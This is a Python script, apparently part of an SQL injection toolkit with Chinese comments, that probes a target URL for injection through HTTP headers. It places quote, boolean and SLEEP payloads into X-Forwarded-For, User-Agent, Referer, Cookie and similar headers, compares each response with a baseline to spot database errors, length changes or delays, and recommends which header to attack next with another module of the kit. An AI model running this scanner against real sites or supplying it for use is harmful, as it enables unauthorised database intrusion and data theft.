#!/usr/bin/env python3
# -*- coding: utf-8 -*-
import os, sys
sys.path.insert(0, os.path.dirname(os.path.dirname(os.path.abspath(__file__))))
from sqli_common import *
"""
请求头探测 —— 参数没戏时，看看是不是头进了 SQL
------------------------------------------------------------------
很多后台会把 X-Forwarded-For 记进日志表、把 User-Agent 存进访问表、
把 Referer 写进来源统计 —— 这些都是拼 SQL 的老地方。
参数上打不动的时候，换这几个头试试，经常能一击命中。
"""
import argparse

HEADERS = ["X-Forwarded-For", "X-Real-IP", "Referer", "User-Agent", "Cookie", "X-Client-IP"]

def main():
    ap = argparse.ArgumentParser(
        description="请求头注入探测：把常见请求头逐个换成注入探针，看哪个头在拼 SQL。",
        epilog="例：python 01_probe/header_scan.py --url http://lab/vuln/get?id=1")
    ap.add_argument("--url", required=True, help="目标 URL（随便一个能正常返回的页面即可）")
    ap.add_argument("--header", action="append", help="额外的自定义头，可多次：--header 'X-Trace: 1'")
    ap.add_argument("--cookie", help="基础 Cookie，探测时会往里面追加")
    ap.add_argument("--timeout", type=float, default=10, help="单次超时秒数，默认 10")
    ap.add_argument("--json", action="store_true", help="输出 JSON")
    a = ap.parse_args()

    base_h = {}
    for h in (a.header or []):
        if ":" in h:
            k, v = h.split(":", 1)
            base_h[k.strip()] = v.strip()

    base = http(a.url, headers=base_h, timeout=a.timeout)
    ok("基线 %d / %dB" % (base.status, base.length))
    base_db = guess_dbms(base.text)

    probes = ["'", "' AND 1=1-- -", "' AND 1=2-- -", "' OR SLEEP(2)-- -"]
    rows, hits = [], []
    for name in HEADERS + list(base_h):
        for pr in probes:
            h = dict(base_h)
            val = "1" + pr
            if name == "Cookie":
                h["Cookie"] = (a.cookie + "; " if a.cookie else "") + "trace=" + val
            else:
                h[name] = val
            r = http(a.url, headers=h, timeout=a.timeout)
            db = guess_dbms(r.text)
            changed = abs(r.length - base.length) > 20 or r.status != base.status
            slow = r.elapsed > 1.5
            if db and not base_db:
                hits.append((name, pr, "报错 " + db))
            elif db:
                hits.append((name, pr, "报错(基线也报)"))
            elif changed or slow:
                hits.append((name, pr, ("慢%.1fs" % r.elapsed) if slow else "长度差%d" % (r.length - base.length)))
        rows.append([name, "命中" if any(x[0] == name for x in hits) else "-"])

    if a.json:
        json_out({"url": a.url, "base": {"status": base.status, "len": base.length},
                  "hits": [{"header": h, "probe": p, "why": w} for h, p, w in hits]})
        return

    print()
    if hits:
        for h, p, w in hits:
            ok("%-16s %-16s %s" % (h, p, w))
        print()
        be = [h for h, p, w in hits if w.startswith("报错") and "基线" not in w]
        if be:
            ok("建议主攻请求头：%s（用 03_error/err_payload.py --header）" % be[0])
        else:
            warn("有差异但没明确报错，可能是盲注，先确认差异是否稳定（多打 3 次）")
    else:
        bad("六个常见请求头都没反应。看看是不是只在参数上：01_probe/param_scan.py")

if __name__ == "__main__":
    main()
